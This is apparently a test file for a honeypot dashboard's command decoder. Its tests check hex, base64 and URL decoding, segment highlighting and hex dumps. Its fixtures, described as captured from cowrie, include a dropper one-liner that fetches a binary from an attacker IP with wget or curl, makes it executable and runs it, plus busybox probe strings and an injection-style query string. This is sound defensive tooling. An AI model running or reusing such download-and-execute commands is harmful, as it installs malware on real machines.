import { describe, expect, it } from 'vitest'
import {
  DECODE_LIMITS,
  commandHeadline,
  decodeCommand,
  decodedLabel,
  hexDump,
} from './commandDecode'

// Shapes taken from live captured commands (cowrie, 7-day window). The
// addresses are attacker infrastructure, not credentials.
const HEX_ECHO =
  "/bin/busybox echo -e '\\x47\\x46\\x49\\x50\\x4b\\x55\\x4e\\x46'"
const LONG_CHAIN =
  ">/var/run/.x&&cd /var/run;>/tmp/.x&&cd /tmp;rm -rf i;wget http://121.202.142.137:48732/i ||curl -O http://121.202.142.137:48732/i;chmod 777 i;./i;/bin/busybox echo -e '\\x47\\x46\\x49\\x50\\x4b\\x55\\x4e\\x46'"

describe('decodeCommand', () => {
  it('decodes hex escapes in an echo -e argument and keeps the command around them', () => {
    const d = decodeCommand(HEX_ECHO)
    expect(d.decoded).toBe("/bin/busybox echo -e 'GFIPKUNF'")
    expect(d.layers).toEqual(['hex'])
    expect(d.nonPrintable).toBe(false)
    expect(d.raw).toBe(HEX_ECHO)
  })

  it('decodes the embedded payload of a long chained command and leaves the URLs unchanged', () => {
    const d = decodeCommand(LONG_CHAIN)
    expect(d.decoded).toContain('wget http://121.202.142.137:48732/i')
    expect(d.decoded?.endsWith("/bin/busybox echo -e 'GFIPKUNF'")).toBe(true)
    expect(d.decoded).not.toContain('\\x4')
  })

  it('decodes a base64 blob in a base64 -d pipeline', () => {
    const d = decodeCommand(
      'echo QVZTSUdOX1ZFUj0xLjAwMDAwClJFR19LRVk9Xwo= | base64 -d',
    )
    expect(d.decoded).toBe('echo AVSIGN_VER=1.00000\nREG_KEY=_\n | base64 -d')
    expect(d.layers).toEqual(['base64'])
  })

  it('shows a non-printable decode as a placeholder with a hex dump', () => {
    const d = decodeCommand("printf '\\x50\\x4b\\x03\\x04\\x00\\x01\\xff'")
    expect(d.decoded).toBe("printf '<non-printable: 7 bytes>'")
    expect(d.nonPrintable).toBe(true)
    expect(d.hexDump?.startsWith('00000000  50 4b 03 04 00 01 ff')).toBe(true)
  })

  it('decodes a plain hex string that is printable text', () => {
    const d = decodeCommand('sh -c 6563686f2068656c6c6f')
    expect(d.decoded).toBe('sh -c echo hello')
    expect(d.layers).toEqual(['hex'])
  })

  it('decodes a hex escape run that itself decodes to a hex string, in one pass', () => {
    // "6563686f68656c6c6f" is "echohello" in hex; the escapes produce the hex text, then it decodes.
    const escaped =
      "echo -e '\\x36\\x35\\x36\\x33\\x36\\x38\\x36\\x66\\x36\\x38\\x36\\x35\\x36\\x63\\x36\\x63\\x36\\x66'"
    const d = decodeCommand(escaped)
    expect(d.decoded).toBe("echo -e 'echohello'")
  })

  it('decodes URL percent-encoding', () => {
    const d = decodeCommand('queryString=aaaa%2b#{16*8787}%2b bbb')
    expect(d.decoded).toBe('queryString=aaaa+#{16*8787}+ bbb')
    expect(d.layers).toEqual(['URL'])
  })

  it('leaves a hex digest alone: it is not printable text', () => {
    const d = decodeCommand(
      'sha256sum e3b0c44298fc1c149afbf4c8996fb92427ae41e4649b934ca495991b7852b855',
    )
    expect(d.decoded).toBeNull()
  })

  it('leaves ordinary commands alone', () => {
    expect(decodeCommand('ls -la /tmp').decoded).toBeNull()
    expect(decodeCommand('').decoded).toBeNull()
  })

  it('does not decode values longer than the input limit', () => {
    const long = '\\x41'.repeat(DECODE_LIMITS.maxInput)
    expect(decodeCommand(long).decoded).toBeNull()
  })
})

describe('decoded segments (the highlight)', () => {
  // The IOC example from the command page: the escape run is the only decoded part.
  const IOC_RAW =
    "/bin/busybox wget;/bin/busybox echo -ne '\\x4c\\x5a\\x44\\x43\\x4d\\x51'"

  it('decodes the escape run in place and marks only that run as decoded', () => {
    const d = decodeCommand(IOC_RAW)
    expect(d.decoded).toBe("/bin/busybox wget;/bin/busybox echo -ne 'LZDCMQ'")
    expect(d.segments).toEqual([
      { text: "/bin/busybox wget;/bin/busybox echo -ne '", decoded: false },
      { text: 'LZDCMQ', decoded: true },
      { text: "'", decoded: false },
    ])
    expect(d.segments.map((s) => s.text).join('')).toBe(d.decoded)
  })

  it('leaves no segments for a value that decodes to nothing', () => {
    const d = decodeCommand('ls -la /tmp')
    expect(d.segments).toEqual([])
  })
})

describe('hexDump', () => {
  it('lays out 16 bytes a line with offsets and an ASCII column', () => {
    const dump = hexDump(Uint8Array.from([0x50, 0x4b, 0x03, 0x04, 0x41, 0x42]))
    expect(dump).toBe(
      `00000000  ${'50 4b 03 04 41 42'.padEnd(47, ' ')}  |PK..AB|`,
    )
  })
})

describe('decodedLabel', () => {
  it('names the layers that produced text', () => {
    expect(decodedLabel(decodeCommand(HEX_ECHO))).toBe('decoded (hex → text)')
    expect(
      decodedLabel(
        decodeCommand("printf '\\x50\\x4b\\x03\\x04\\x00\\x01\\xff'"),
      ),
    ).toBe('decoded (hex → text, non-printable bytes as hex dump)')
  })
})

describe('commandHeadline', () => {
  it('titles an IOC command with its decoded form', () => {
    expect(
      commandHeadline(
        "/bin/busybox wget;/bin/busybox echo -ne '\\x4c\\x5a\\x44\\x43\\x4d\\x51'",
      ),
    ).toBe("/bin/busybox wget;/bin/busybox echo -ne 'LZDCMQ'")
  })
  it('keeps an undecodable value as captured and cuts it to the limit', () => {
    expect(commandHeadline('ls -la /tmp')).toBe('ls -la /tmp')
    expect(commandHeadline('a'.repeat(100), 20)).toBe(`${'a'.repeat(19)}…`)
  })
})
